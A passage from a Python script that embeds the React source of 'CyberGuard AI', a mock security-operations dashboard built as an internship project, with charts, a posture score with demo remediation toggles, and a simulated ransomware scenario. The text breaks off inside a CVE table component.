# Python script to generate a clean, simple, engaging, and user-friendly CyberGuard AI app.js
import os

app_code = r'''/* ============================================================
   CYBERGUARD AI — Intelligent Threat Detection Platform
   Infosys Internship Project
   Simple · Engaging · Clear · 4 Core Modules Architecture
   ============================================================ */
const { useState, useEffect, useRef } = React;

function useClock() {
  const [now, setNow] = useState(new Date());
  useEffect(() => {
    const t = setInterval(() => setNow(new Date()), 1000);
    return () => clearInterval(t);
  }, []);
  return now;
}

/* ── Stable Static Charts ──────────────────────────────────── */
const CHART_TOOLTIP = {
  backgroundColor: '#0c1626',
  borderColor: 'rgba(255,255,255,0.12)',
  borderWidth: 1,
  titleColor: '#f1f5f9',
  bodyColor: '#94a3b8',
  padding: 8,
  cornerRadius: 4
};
const CHART_LEGEND = {
  labels: { color: '#94a3b8', font: { size: 11 }, boxWidth: 10, padding: 12 }
};
const CHART_SCALES = {
  x: { ticks: { color: '#64748b', font: { size: 10 } }, grid: { color: 'rgba(255,255,255,0.03)' } },
  y: { ticks: { color: '#64748b', font: { size: 10 } }, grid: { color: 'rgba(255,255,255,0.04)' } }
};

function LineChart({ data, height = 210 }) {
  const canvasRef = useRef(null);
  const chartInstance = useRef(null);
  useEffect(() => {
    if (!canvasRef.current) return;
    if (chartInstance.current) chartInstance.current.destroy();
    chartInstance.current = new Chart(canvasRef.current, {
      type: 'line',
      data,
      options: {
        responsive: true,
        maintainAspectRatio: false,
        animation: false,
        interaction: { mode: 'index', intersect: false },
        plugins: { legend: { position: 'top', ...CHART_LEGEND }, tooltip: CHART_TOOLTIP },
        scales: CHART_SCALES
      }
    });
    return () => { if (chartInstance.current) chartInstance.current.destroy(); };
  }, [data]);
  return <canvas ref={canvasRef} style={{ height }} />;
}

function DoughnutChart({ data, height = 190, centerVal, centerSub }) {
  const canvasRef = useRef(null);
  const chartInstance = useRef(null);
  useEffect(() => {
    if (!canvasRef.current) return;
    if (chartInstance.current) chartInstance.current.destroy();
    chartInstance.current = new Chart(canvasRef.current, {
      type: 'doughnut',
      data,
      options: {
        responsive: true,
        maintainAspectRatio: false,
        animation: false,
        cutout: '72%',
        plugins: { legend: { position: 'right', ...CHART_LEGEND }, tooltip: CHART_TOOLTIP }
      }
    });
    return () => { if (chartInstance.current) chartInstance.current.destroy(); };
  }, [data]);
  return (
    <div className="chart-wrap" style={{ height }}>
      <canvas ref={canvasRef} style={{ height }} />
      {centerVal && (
        <div className="chart-ctr">
          <div className="chart-cv">{centerVal}</div>
          {centerSub && <div className="chart-cs">{centerSub}</div>}
        </div>
      )}
    </div>
  );
}

function BarChart({ data, height = 210 }) {
  const canvasRef = useRef(null);
  const chartInstance = useRef(null);
  useEffect(() => {
    if (!canvasRef.current) return;
    if (chartInstance.current) chartInstance.current.destroy();
    chartInstance.current = new Chart(canvasRef.current, {
      type: 'bar',
      data,
      options: {
        responsive: true,
        maintainAspectRatio: false,
        animation: false,
        plugins: { legend: { position: 'top', ...CHART_LEGEND }, tooltip: CHART_TOOLTIP },
        scales: CHART_SCALES
      }
    });
    return () => { if (chartInstance.current) chartInstance.current.destroy(); };
  }, [data]);
  return <canvas ref={canvasRef} style={{ height }} />;
}

/* ── Circular Posture Ring Gauge ───────────────────────────── */
function PostureRing({ score, grade, statusColor }) {
  const r = 34;
  const c = 2 * Math.PI * r;
  const offset = c * (1 - score / 100);
  return (
    <div style={{ position: 'relative', width: 84, height: 84, flexShrink: 0 }}>
      <svg width="84" height="84" viewBox="0 0 84 84">
        <circle cx="42" cy="42" r={r} fill="none" stroke="rgba(255,255,255,0.08)" strokeWidth="7" />
        <circle
          cx="42" cy="42" r={r} fill="none" stroke={statusColor} strokeWidth="7"
          strokeDasharray={c} strokeDashoffset={offset}
          strokeLinecap="round" transform="rotate(-90 42 42)"
          style={{ transition: 'stroke-dashoffset 0.4s ease, stroke 0.4s ease' }}
        />
      </svg>
      <div style={{ position: 'absolute', inset: 0, display: 'flex', flexDirection: 'column', alignItems: 'center', justifyContent: 'center' }}>
        <div style={{ fontSize: 24, fontWeight: 900, fontFamily: 'monospace', color: '#fff', lineHeight: 1 }}>{grade}</div>
        <div style={{ fontSize: 10.5, color: statusColor, fontWeight: 700, fontFamily: 'monospace', marginTop: 3 }}>{score}%</div>
      </div>
    </div>
  );
}

/* ── Evaluated Risk Meter Gauge ────────────────────────────── */
function RiskGauge({ value, size = 160 }) {
  const pct = Math.min(100, Math.max(0, value)) / 100;
  const r = 58;
  const cx = 80;
  const cy = 84;
  const len = Math.PI * r;
  const offset = len * (1 - pct);
  const color = value >= 75 ? '#ef4444' : value >= 50 ? '#f97316' : value >= 25 ? '#eab308' : '#22c55e';
  const label = value >= 75 ? 'CRITICAL RISK' : value >= 50 ? 'HIGH RISK' : value >= 25 ? 'MODERATE' : 'CLEAN & SAFE';

  return (
    <svg width={size} height={size * 0.65} viewBox="0 0 160 105" style={{ overflow: 'visible' }}>
      <path d={`M${cx - r},${cy} A${r},${r} 0 0,1 ${cx + r},${cy}`} fill="none" stroke="rgba(255,255,255,0.08)" strokeWidth="10" strokeLinecap="round" />
      <path d={`M${cx - r},${cy} A${r},${r} 0 0,1 ${cx + r},${cy}`} fill="none" stroke={color} strokeWidth="10" strokeLinecap="round" strokeDasharray={len} strokeDashoffset={offset} style={{ transition: 'stroke-dashoffset 0.4s ease' }} />
      <text x="80" y="72" textAnchor="middle" fill={color} fontSize="26" fontWeight="900" fontFamily="monospace">{value}</text>
      <text x="80" y="88" textAnchor="middle" fill={color} fontSize="10" fontWeight="700" letterSpacing="1">{label}</text>
      <text x="80" y="100" textAnchor="middle" fill="#64748b" fontSize="8.5">RISK INDEX (0-100)</text>
    </svg>
  );
}

/* ══════════════════════════════════════════════════════════════
   SHARED COMPONENT: SECURITY POSTURE COMMAND CENTER
   Interactive Remediation Toggles (Cause & Effect)
   ══════════════════════════════════════════════════════════════ */
function PostureCommandCenter({ onRemediateChange }) {
  const [remediations, setRemediations] = useState({
    patchGateway: false,
    isolateHost: false,
    enforceMfa: false
  });

  const baseScore = 74;
  const bonus = (remediations.patchGateway ? 12 : 0) +
                (remediations.isolateHost ? 8 : 0) +
                (remediations.enforceMfa ? 6 : 0);
  const currentScore = Math.min(100, baseScore + bonus);

  const grade = currentScore >= 95 ? 'A+' : currentScore >= 85 ? 'A' : currentScore >= 75 ? 'B' : 'C';
  const statusVerdict = currentScore >= 95 ? 'HARDENED & FULLY SECURE' : currentScore >= 80 ? 'CONTROLLED RESILIENCE' : 'ACTION RECOMMENDED (ELEVATED)';
  const statusColor = currentScore >= 90 ? '#22c55e' : currentScore >= 75 ? '#eab308' : '#ef4444';

  const toggleRemediation = (key) => {
    setRemediations(prev => {
      const updated = { ...prev, [key]: !prev[key] };
      if (onRemediateChange) onRemediateChange(updated);
      return updated;
    });
  };

  return (
    <div className="card" style={{ background: 'linear-gradient(180deg, #0e1e36 0%, var(--s2) 100%)', border: '1px solid rgba(59,130,246,0.35)', padding: 18 }}>
      {/* Executive Meta Header */}
      <div style={{ display: 'flex', justifyContent: 'space-between', alignItems: 'center', marginBottom: 12, flexWrap: 'wrap', gap: 10 }}>
        <div style={{ display: 'flex', alignItems: 'center', gap: 8 }}>
          <span className="live-ind" style={{ color: currentScore >= 90 ? '#22c55e' : '#f97316' }}>
            {currentScore >= 90 ? 'SYSTEM STATUS: FULLY PROTECTED' : 'DEFCON 3: ELEVATED THREAT MITIGATION ACTIVE'}
          </span>
        </div>
        <div style={{ display: 'flex', gap: 12, fontSize: 11.5, color: '#94a3b8' }}>
          <span><b>Target Patient Zero:</b> <code style={{ color: '#f87171' }}>192.168.1.50</code></span>
          <span><b>Detection Speed (MTTD):</b> <b style={{ color: '#22c55e' }}>4.2 min</b></span>
          <span><b>Automated Response (MTTR):</b> <b style={{ color: '#60a5fa' }}>8.5 min</b></span>
        </div>
      </div>

      <div style={{ display: 'flex', alignItems: 'center', justifyContent: 'space-between', gap: 16, flexWrap: 'wrap', marginBottom: 14 }}>
        <div style={{ display: 'flex', alignItems: 'center', gap: 16 }}>
          <PostureRing score={currentScore} grade={grade} statusColor={statusColor} />
          <div>
            <div style={{ display: 'flex', alignItems: 'center', gap: 8 }}>
              <h2 style={{ fontSize: 16, fontWeight: 800, color: '#f1f5f9' }}>
                Enterprise Security Posture Health: {currentScore} / 100
              </h2>
              <span style={{ fontSize: 10.5, padding: '2px 8px', borderRadius: 4, background: `${statusColor}22`, color: statusColor, border: `1px solid ${statusColor}44`, fontWeight: 700 }}>
                {statusVerdict}
              </span>
            </div>
            <p style={{ fontSize: 12, color: '#94a3b8', marginTop: 3 }}>
              {currentScore === 100
                ? 'All primary threat vectors neutralized! Gateway patched, host quarantined, and domain credentials protected.'
                : 'Firewall is blocking external sweeps, but host 192.168.1.50 requires containment to prevent ransomware lateral movement.'}
            </p>
          </div>
        </div>

        <div style={{ textAlign: 'right' }}>
          <div style={{ fontSize: 10, color: '#64748b', fontWeight: 700 }}>COMPLIANCE SCORE</div>
          <div style={{ fontSize: 16, fontWeight: 900, color: '#60a5fa', fontFamily: 'monospace' }}>
            NIST CSF: 88% &bull; ISO 27001: 82%
          </div>
        </div>
      </div>

      {/* 4 Clean Defense Pillars */}
      <div style={{ display: 'grid', gridTemplateColumns: 'repeat(4, 1fr)', gap: 10, marginBottom: 14 }}>
        <div style={{ background: 'var(--s1)', borderRadius: 6, padding: '10px 12px', border: '1px solid var(--b)' }}>
          <div style={{ display: 'flex', justifyContent: 'space-between', fontSize: 10, color: '#64748b', fontWeight: 700 }}>
            <span>PILLAR 1</span>
            <span style={{ color: '#22c55e' }}>SECURE (94%)</span>
          </div>
          <div style={{ fontSize: 12, fontWeight: 700, color: '#f1f5f9', marginTop: 2 }}>🌐 Perimeter & WAF</div>
          <div style={{ fontSize: 10.5, color: '#94a3b8', marginTop: 2 }}>Dropping 380 malicious probes/min. Zero port bypass.</div>
        </div>

        <div style={{ background: 'var(--s1)', borderRadius: 6, padding: '10px 12px', border: '1px solid var(--b)' }}>
          <div style={{ display: 'flex', justifyContent: 'space-between', fontSize: 10, color: '#64748b', fontWeight: 700 }}>
            <span>PILLAR 2</span>
            <span style={{ color: remediations.isolateHost ? '#22c55e' : '#ef4444' }}>
              {remediations.isolateHost ? 'QUARANTINED (96%)' : '1 THREAT ACTIVE'}
            </span>
          </div>
          <div style={{ fontSize: 12, fontWeight: 700, color: '#f1f5f9', marginTop: 2 }}>🖥️ Endpoint Fleet</div>
          <div style={{ fontSize: 10.5, color: '#94a3b8', marginTop: 2 }}>
            {remediations.isolateHost ? 'Host 192.168.1.50 isolated via EDR API.' : 'Host 192.168.1.50 flagged for LockBit 3.0 stager.'}
          </div>
        </div>

        <div style={{ background: 'var(--s1)', borderRadius: 6, padding: '10px 12px', border: '1px solid var(--b)' }}>
          <div style={{ display: 'flex', justifyContent: 'space-between', fontSize: 10, color: '#64748b', fontWeight: 700 }}>
            <span>PILLAR 3</span>
            <span style={{ color: remediations.enforceMfa ? '#22c55e' : '#eab308' }}>
              {remediations.enforceMfa ? 'ENFORCED (94%)' : 'ATTENTION (72%)'}
            </span>
          </div>
          <div style={{ fontSize: 12, fontWeight: 700, color: '#f1f5f9', marginTop: 2 }}>🔑 Identity & Access</div>
          <div style={{ fontSize: 10.5, color: '#94a3b8', marginTop: 2 }}>
            {remediations.enforceMfa ? 'MFA active on domain admins. Kerberos TGT safe.' : '3 admin service accounts require MFA enforcement.'}
          </div>
        </div>

        <div style={{ background: 'var(--s1)', borderRadius: 6, padding: '10px 12px', border: '1px solid var(--b)' }}>
          <div style={{ display: 'flex', justifyContent: 'space-between', fontSize: 10, color: '#64748b', fontWeight: 700 }}>
            <span>PILLAR 4</span>
            <span style={{ color: '#22c55e' }}>COMPLIANT (92%)</span>
          </div>
          <div style={{ fontSize: 12, fontWeight: 700, color: '#f1f5f9', marginTop: 2 }}>☁️ Cloud & S3 Storage</div>
          <div style={{ fontSize: 10.5, color: '#94a3b8', marginTop: 2 }}>All AWS S3 buckets private and KMS encrypted.</div>
        </div>
      </div>

      {/* Interactive Cause-and-Effect Buttons (Demo Controls) */}
      <div style={{ background: 'var(--s1)', borderRadius: 6, padding: '10px 14px', border: '1px solid var(--b)', display: 'flex', alignItems: 'center', justifyContent: 'space-between', flexWrap: 'wrap', gap: 10 }}>
        <div style={{ fontSize: 11.5, color: '#f1f5f9', fontWeight: 600, display: 'flex', alignItems: 'center', gap: 6 }}>
          <span>🛠️</span>
          <span><b>Interactive Defense Controls:</b> Click buttons to mitigate threats and raise security posture:</span>
        </div>
        <div style={{ display: 'flex', gap: 8, flexWrap: 'wrap' }}>
          <div
            className={`improver-chip${remediations.patchGateway ? ' applied' : ''}`}
            onClick={() => toggleRemediation('patchGateway')}
          >
            <span>{remediations.patchGateway ? '✔' : '＋'}</span>
            <span>Apply PAN-OS Firewall Patch (+12 pts)</span>
          </div>
          <div
            className={`improver-chip${remediations.isolateHost ? ' applied' : ''}`}
            onClick={() => toggleRemediation('isolateHost')}
          >
            <span>{remediations.isolateHost ? '✔' : '＋'}</span>
            <span>Quarantine Infected File Server (+8 pts)</span>
          </div>
          <div
            className={`improver-chip${remediations.enforceMfa ? ' applied' : ''}`}
            onClick={() => toggleRemediation('enforceMfa')}
          >
            <span>{remediations.enforceMfa ? '✔' : '＋'}</span>
            <span>Enforce MFA on Domain Admins (+6 pts)</span>
          </div>
        </div>
      </div>
    </div>
  );
}

/* ══════════════════════════════════════════════════════════════
   TAB 1: EXECUTIVE SOC OVERVIEW (COMBINES ALL 4 MODULES)
   ══════════════════════════════════════════════════════════════ */
/* ── Project Statement & 5 Key Outcomes Showcase ── */
function ProjectScopeCard({ onSwitchTab }) {
  const [expanded, setExpanded] = useState(true);

  const outcomes = [
    {
      id: 1,
      icon: '🤖',
      title: 'AI Threat Identification & Prioritization',
      tech: 'Random Forest & Scikit-Learn',
      status: 'VERIFIED',
      desc: 'Multi-class attack classification (Ransomware, Brute-Force, C2, Port Scans) trained on 1,200 events.',
      moduleTab: 'module2'
    },
    {
      id: 2,
      icon: '⚖️',
      title: 'Automated Threat Scoring & Risk Assessment',
      tech: 'Dynamic Weighted Formula (0–100)',
      status: 'VERIFIED',
      desc: 'Normalized scoring: 35% Threat Severity + 25% Asset Tier + 20% Anomaly + 20% CVE Exposure.',
      moduleTab: 'module3'
    },
    {
      id: 3,
      icon: '🔍',
      title: 'Abnormal Security Activity Detection',
      tech: 'Isolation Forest (Contamination=0.15)',
      status: 'VERIFIED',
      desc: 'Unsupervised outlier engine detecting unusual login bursts, port scans, and data transfers.',
      moduleTab: 'module2'
    },
    {
      id: 4,
      icon: '🛡️',
      title: 'Real-Time Posture Health Visibility',
      tech: 'Live Health Dial (74 → 100/100)',
      status: 'LIVE DEMO',
      desc: 'Continuous enterprise health tracking with 3 dynamic 1-click remediation buttons to simulate posture hardening.',
      moduleTab: 'overview'
    },
    {
      id: 5,
      icon: '⚡',
      title: 'Actionable Intelligence & Response',
      tech: '1-Click SOAR & ReportLab PDF',
      status: 'VERIFIED',
      desc: 'Instant host quarantine, threat IP blocking, and automated executive CISO PDF & Pandas CSV report exports.',
      moduleTab: 'module4'
    }
  ];

  return (
    <div className="card" style={{
      background: 'linear-gradient(180deg, #0b1a30 0%, #0d1f3b 100%)',
      border: '1px solid rgba(59,130,246,0.35)',
      padding: '16px 18px',
      boxShadow: '0 4px 20px rgba(0,0,0,0.25)'
    }}>
      <div style={{ display: 'flex', justifyContent: 'space-between', alignItems: 'center', flexWrap: 'wrap', gap: 10 }}>
        <div style={{ display: 'flex', alignItems: 'center', gap: 10 }}>
          <div style={{
            fontSize: 22,
            background: 'rgba(59,130,246,0.15)',
            border: '1px solid rgba(59,130,246,0.3)',
            borderRadius: 8,
            width: 38,
            height: 38,
            display: 'flex',
            alignItems: 'center',
            justifyContent: 'center'
          }}>🎯</div>
          <div>
            <div style={{ display: 'flex', alignItems: 'center', gap: 8, flexWrap: 'wrap' }}>
              <h2 style={{ fontSize: 15, fontWeight: 800, color: '#f1f5f9', letterSpacing: 0.3, margin: 0 }}>
                PROJECT: AI-ASSISTED THREAT DETECTION DASHBOARD
              </h2>
              <span className="pill p-blue" style={{ fontSize: 10 }}>Infosys Internship Project</span>
            </div>
            <div style={{ fontSize: 11, color: '#94a3b8', marginTop: 2 }}>
              Tagline: <i style={{ color: '#60a5fa' }}>"Detect Threats. Analyze Risks. Secure Systems."</i> &bull; 4 Core Syllabus Modules Fully Implemented
            </div>
          </div>
        </div>

        <div style={{ display: 'flex', alignItems: 'center', gap: 8 }}>
          <button
            className="tbtn"
            style={{ fontSize: 11, padding: '5px 12px', background: 'var(--s2)', border: '1px solid var(--b)' }}
            onClick={() => setExpanded(!expanded)}
          >
            {expanded ? '▲ Collapse Project Statement' : '▼ View Statement & 5 Outcomes'}
          </button>
        </div>
      </div>

      {expanded && (
        <div style={{ marginTop: 14, paddingTop: 14, borderTop: '1px solid rgba(255,255,255,0.06)' }}>
          <div style={{
            background: 'rgba(15, 23, 42, 0.65)',
            borderLeft: '3px solid #3b82f6',
            borderRadius: '0 6px 6px 0',
            padding: '10px 14px',
            marginBottom: 14
          }}>
            <div style={{ fontSize: 10, fontWeight: 700, color: '#60a5fa', textTransform: 'uppercase', letterSpacing: 0.5, marginBottom: 3 }}>
              📋 Official Project Statement & Objective
            </div>
            <div style={{ fontSize: 11.5, color: '#cbd5e1', lineHeight: 1.55 }}>
              An AI-powered cybersecurity monitoring and threat detection platform that assists security analysts in identifying, prioritizing, and responding to potential cyber threats through intelligent analytics and real-time security monitoring. By leveraging machine learning algorithms (Random Forest, Isolation Forest), threat intelligence feeds, anomaly detection, and event analytics, the platform provides actionable insights into organizational cybersecurity risks.
            </div>
          </div>

          <div style={{ marginBottom: 12 }}>
            <div style={{ fontSize: 11, fontWeight: 700, color: '#94a3b8', marginBottom: 8, display: 'flex', alignItems: 'center', gap: 6 }}>
              <span>🏆</span>
              <span>5 Core Project Outcomes (100% Implemented & Verified):</span>
            </div>
            <div style={{ display: 'grid', gridTemplateColumns: 'repeat(5, 1fr)', gap: 10 }}>
              {outcomes.map(o => (
                <div
                  key={o.id}
                  onClick={() => o.moduleTab && onSwitchTab(o.moduleTab)}
                  style={{
                    background: 'var(--s1)',
                    border: '1px solid var(--b)',
                    borderRadius: 6,
                    padding: '10px',
                    display: 'flex',
                    flexDirection: 'column',
                    justifyContent: 'space-between',
                    cursor: o.moduleTab ? 'pointer' : 'default',
                    transition: 'all 0.2s ease'
                  }}
                >
                  <div>
                    <div style={{ display: 'flex', justifyContent: 'space-between', alignItems: 'center', marginBottom: 4 }}>
                      <span style={{ fontSize: 16 }}>{o.icon}</span>
                      <span style={{ fontSize: 8.5, fontWeight: 800, padding: '1px 5px', borderRadius: 3, background: 'rgba(34,197,94,0.15)', color: '#22c55e', border: '1px solid rgba(34,197,94,0.3)' }}>
                        ✓ DONE
                      </span>
                    </div>
                    <div style={{ fontSize: 11, fontWeight: 700, color: '#f1f5f9', lineHeight: 1.3, marginBottom: 4 }}>
                      {o.title}
                    </div>
                    <div style={{ fontSize: 9.5, color: '#60a5fa', fontWeight: 600, marginBottom: 4 }}>
                      {o.tech}
                    </div>
                    <div style={{ fontSize: 9.5, color: '#94a3b8', lineHeight: 1.35 }}>
                      {o.desc}
                    </div>
                  </div>
                  {o.moduleTab && (
                    <div style={{ marginTop: 8, fontSize: 9, color: '#38bdf8', fontWeight: 600, display: 'flex', alignItems: 'center', gap: 3 }}>
                      <span>Test in Module</span> ➔
                    </div>
                  )}
                </div>
              ))}
            </div>
          </div>

          <div style={{ display: 'flex', alignItems: 'center', gap: 8, flexWrap: 'wrap', paddingTop: 8, borderTop: '1px solid rgba(255,255,255,0.04)' }}>
            <span style={{ fontSize: 10.5, fontWeight: 700, color: '#64748b' }}>Key Technologies:</span>
            {[
              ['🤖 Scikit-Learn ML', '#22c55e'],
              ['🌲 Isolation Forest (Anomalies)', '#22c55e'],
              ['🌳 Random Forest (Classifier)', '#22c55e'],
              ['⚡ FastAPI Backend (Port 8000)', '#60a5fa'],
              ['🛡️ MITRE ATT&CK Matrix', '#f59e0b'],
              ['🔒 CVE / NVD Intelligence', '#ef4444'],
              ['📄 ReportLab PDF Reports', '#c084fc'],
              ['📊 Pandas Forensics', '#38bdf8']
            ].map(([lbl, clr]) => (
              <span key={lbl} style={{
                fontSize: 9.5,
                padding: '2px 8px',
                background: 'var(--s2)',
                border: '1px solid var(--b)',
                borderRadius: 4,
                color: clr,
                fontWeight: 600
              }}>
                {lbl}
              </span>
            ))}
          </div>
        </div>
      )}
    </div>
  );
}

function OverviewPage({ onSwitchTab }) {
  const [simulatedAttack, setSimulatedAttack] = useState(false);

  const hourlyData = {
    labels: HOURLY.labels,
    datasets: [
      { label: 'Critical Threats', data: HOURLY.critical, borderColor: '#ef4444', backgroundColor: 'rgba(239,68,68,0.08)', tension: 0.2, fill: true, borderWidth: 2, pointRadius: 0 },
      { label: 'High Severity', data: HOURLY.high, borderColor: '#f97316', backgroundColor: 'rgba(249,115,22,0.05)', tension: 0.2, fill: true, borderWidth: 2, pointRadius: 0 },
      { label: 'Routine Ingress', data: HOURLY.medium, borderColor: '#3b82f6', backgroundColor: 'rgba(59,130,246,0.02)', tension: 0.2, fill: true, borderWidth: 1.5, pointRadius: 0 }
    ]
  };

  const attackData = {
    labels: ATTACK_TYPES.labels,
    datasets: [
      {
        data: ATTACK_TYPES.data,
        backgroundColor: ATTACK_TYPES.colors,
        borderWidth: 1,
        borderColor: '#0c1626'
      }
    ]
  };

  return (
    <div style={{ display: 'flex', flexDirection: 'column', gap: 14 }}>
      {/* Project Scope & 5 Outcomes Hero */}
      <ProjectScopeCard onSwitchTab={onSwitchTab} />

      {/* Executive Command Center */}
      <PostureCommandCenter />

      {/* 4 Core Internship Modules Navigation Cards */}
      <div style={{ display: 'grid', gridTemplateColumns: 'repeat(4, 1fr)', gap: 12 }}>
        <div
          onClick={() => onSwitchTab('module1')}
          className="card"
          style={{ cursor: 'pointer', transition: 'all 0.2s ease', border: '1px solid rgba(59,130,246,0.3)', padding: 14 }}
        >
          <div style={{ display: 'flex', justifyContent: 'space-between', alignItems: 'center', marginBottom: 4 }}>
            <span style={{ fontSize: 20 }}>🌐</span>
            <span className="pill p-blue">Module 1</span>
          </div>
          <div style={{ fontSize: 13, fontWeight: 700, color: '#f1f5f9' }}>Security Data & Threat Intelligence</div>
          <div style={{ fontSize: 11, color: '#94a3b8', marginTop: 3 }}>
            Log collection, normalization, CVE intelligence, and MITRE ATT&CK framework mapping.
          </div>
          <div style={{ marginTop: 8, fontSize: 10.5, color: '#60a5fa', fontWeight: 600 }}>Explore Module 1 ➔</div>
        </div>

        <div
          onClick={() => onSwitchTab('module2')}
          className="card"
          style={{ cursor: 'pointer', transition: 'all 0.2s ease', border: '1px solid rgba(34,197,94,0.3)', padding: 14 }}
        >
          <div style={{ display: 'flex', justifyContent: 'space-between', alignItems: 'center', marginBottom: 4 }}>
            <span style={{ fontSize: 20 }}>🤖</span>
            <span className="pill p-green">Module 2</span>
          </div>
          <div style={{ fontSize: 13, fontWeight: 700, color: '#f1f5f9' }}>AI Threat Detection & Anomalies</div>
          <div style={{ fontSize: 11, color: '#94a3b8', marginTop: 3 }}>
            Isolation Forest anomalies, Random Forest classifier, and 1-click forensic log scanner.
          </div>
          <div style={{ marginTop: 8, fontSize: 10.5, color: '#22c55e', fontWeight: 600 }}>Scan Log Files ➔</div>
        </div>

        <div
          onClick={() => onSwitchTab('module3')}
          className="card"
          style={{ cursor: 'pointer', transition: 'all 0.2s ease', border: '1px solid rgba(249,115,22,0.3)', padding: 14 }}
        >
          <div style={{ display: 'flex', justifyContent: 'space-between', alignItems: 'center', marginBottom: 4 }}>
            <span style={{ fontSize: 20 }}>⚡</span>
            <span className="pill p-orange">Module 3</span>
          </div>
          <div style={{ fontSize: 13, fontWeight: 700, color: '#f1f5f9' }}>Risk Prioritization & Intelligence</div>
          <div style={{ fontSize: 11, color: '#94a3b8', marginTop: 3 }}>
            Multi-source correlation, dynamic risk score formula (0-100), and 1-click containment.
          </div>
          <div style={{ marginTop: 8, fontSize: 10.5, color: '#f97316', fontWeight: 600 }}>Inspect Risks ➔</div>
        </div>

        <div
          onClick={() => onSwitchTab('module4')}
          className="card"
          style={{ cursor: 'pointer', transition: 'all 0.2s ease', border: '1px solid rgba(168,85,247,0.3)', padding: 14 }}
        >
          <div style={{ display: 'flex', justifyContent: 'space-between', alignItems: 'center', marginBottom: 4 }}>
            <span style={{ fontSize: 20 }}>📊</span>
            <span className="pill p-purple">Module 4</span>
          </div>
          <div style={{ fontSize: 13, fontWeight: 700, color: '#f1f5f9' }}>Threat Monitoring & Reporting</div>
          <div style={{ fontSize: 11, color: '#94a3b8', marginTop: 3 }}>
            Real-time attack trends, executive CISO suite, and ReportLab PDF & Pandas CSV export.
          </div>
          <div style={{ marginTop: 8, fontSize: 10.5, color: '#c084fc', fontWeight: 600 }}>Export PDF Report ➔</div>
        </div>
      </div>

      {/* Interactive Live Attack Simulator (High Presentation Engagement) */}
      <div className="card" style={{ background: 'var(--s2)', border: '1px solid rgba(239,68,68,0.35)', padding: 16 }}>
        <div style={{ display: 'flex', justifyContent: 'space-between', alignItems: 'center', marginBottom: 8, flexWrap: 'wrap', gap: 10 }}>
          <div>
            <div style={{ fontSize: 14, fontWeight: 800, color: '#f87171', display: 'flex', alignItems: 'center', gap: 7 }}>
              <span>🚨</span>
              <span>LIVE ATTACK SCENARIO: LockBit 3.0 Ransomware Campaign</span>
            </div>
            <div style={{ fontSize: 11.5, color: '#94a3b8', marginTop: 2 }}>
              Adversary at <code>103.21.244.9</code> exploited CVE-2024-3400 to stage a reverse shell on Finance Host (<code>192.168.1.50</code>).
            </div>
          </div>
          <div style={{ display: 'flex', gap: 8 }}>
            <button
              className={simulatedAttack ? "tbtn primary" : "tbtn danger"}
              onClick={() => setSimulatedAttack(!simulatedAttack)}
            >
              {simulatedAttack ? '✔ AI COUNTERMEASURES DEPLOYED (CONTAINED)' : '⚡ RUN 1-CLICK AI CONTAINMENT (ISOLATE HOST)'}
            </button>
          </div>
        </div>

        {simulatedAttack && (
          <div style={{ marginTop: 8, background: 'var(--green-d)', border: '1px solid rgba(34,197,94,0.4)', borderRadius: 6, padding: '8px 12px', color: 'var(--green)', fontSize: 11.5, fontWeight: 600 }}>
            ✔ Host 192.168.1.50 quarantined via EDR API. Outbound C2 beacon to 185.56.80.14 null-routed at border firewall. Threat resolved!
          </div>
        )}
      </div>

      {/* Attack Topology Graph */}
      <div className="card">
        <div className="card-hdr">
          <div className="card-ttl"><span className="ic">🗺️</span>Enterprise Attack Path Topology</div>
          <span style={{ fontSize: 11, color: '#94a3b8' }}>Click any node below to inspect security state</span>
        </div>
        <div className="topology-graph">
          {[
            { icon: '💀', title: 'Adversary IP', sub: '103.21.244.9', status: 'compromised', desc: 'Active scanning origin initiating exploit payloads.' },
            { icon: '🛡️', title: 'Palo Alto WAF', sub: '10.0.0.254', status: 'shielded', desc: 'Perimeter firewall active. 380 ingress probes dropped.' },
            { icon: '🖥️', title: 'Finance Server', sub: '192.168.1.50', status: simulatedAttack ? 'shielded' : 'compromised', desc: simulatedAttack ? 'Quarantined via EDR. VSS shadows safe.' : 'Vulnerability CVE-2024-3400 exploited. Stager active.' },
            { icon: '🔑', title: 'Domain Controller', sub: '10.0.0.1', status: 'shielded', desc: 'Pass-the-Hash attempt blocked. Kerberos tickets safe.' },
            { icon: '☁️', title: 'C2 Exfiltration', sub: '185.56.80.14', status: 'compromised', desc: 'Ransomware C2 server. Outbound port 443 blocked.' }
          ].map((n, i) => (
            <React.Fragment key={n.title}>
              <div
                className={`topo-node ${n.status}`}
                onClick={() => alert(`${n.title} (${n.sub}):\n\n${n.desc}`)}
              >
                <div className="tn-icon">{n.icon}</div>
                <div className="tn-title">{n.title}</div>
                <div className="tn-ip">{n.sub}</div>
                <div className="tn-sub" style={{ color: n.status === 'shielded' ? '#22c55e' : '#ef4444' }}>
                  {n.status === 'shielded' ? 'SECURE' : 'COMPROMISED'}
                </div>
              </div>
              {i < 4 && (
                <div className="topo-arrow">
                  <span className="topo-arrow-lbl">{i === 0 ? 'INGRESS' : i === 1 ? 'EXPLOIT' : i === 2 ? 'LATERAL' : 'EXFIL'}</span>
                  <span>➔</span>
                </div>
              )}
            </React.Fragment>
          ))}
        </div>
      </div>

      {/* Live Charts */}
      <div className="g21">
        <div className="card">
          <div className="card-hdr">
            <div className="card-ttl"><span className="ic">📈</span>24-Hour Telemetry Velocity</div>
            <div className="live-ind">HOURLY (14.2 K/s)</div>
          </div>
          <div style={{ height: 210 }}>
            <LineChart data={hourlyData} height={210} />
          </div>
        </div>
        <div className="card">
          <div className="card-hdr">
            <div className="card-ttl"><span className="ic">🎯</span>Attack Vector Classification</div>
          </div>
          <DoughnutChart data={attackData} height={210} centerVal="271" centerSub="Incursions" />
        </div>
      </div>
    </div>
  );
}

/* ══════════════════════════════════════════════════════════════
   MODULE 1: DATA AGGREGATION & THREAT INTELLIGENCE LAYER
   ══════════════════════════════════════════════════════════════ */

/* ══════════════════════════════════════════════════════════════
   MODULE 1 SUB-COMPONENTS: CVE, MITRE, THREAT FEEDS & GEOMAP
   ══════════════════════════════════════════════════════════════ */
function CVETable() {
  const [filter, setFilter] = useState('ALL');
  const filtered = filter === 'ALL' ? CVES : CVES.filter(c => c.severity.toUpperCase() === filter);

  return (
    <div className="card">
      <div className="card-hdr" style={{ display: 'flex', justifyContent: 'space-between', alignItems: 'center' }}>
        <div className="card-ttl"><span className="ic">🛡️</span>Active CVE Vulnerability Intelligence</div>
        <div style={{ display: 'flex', gap: 6 }}>
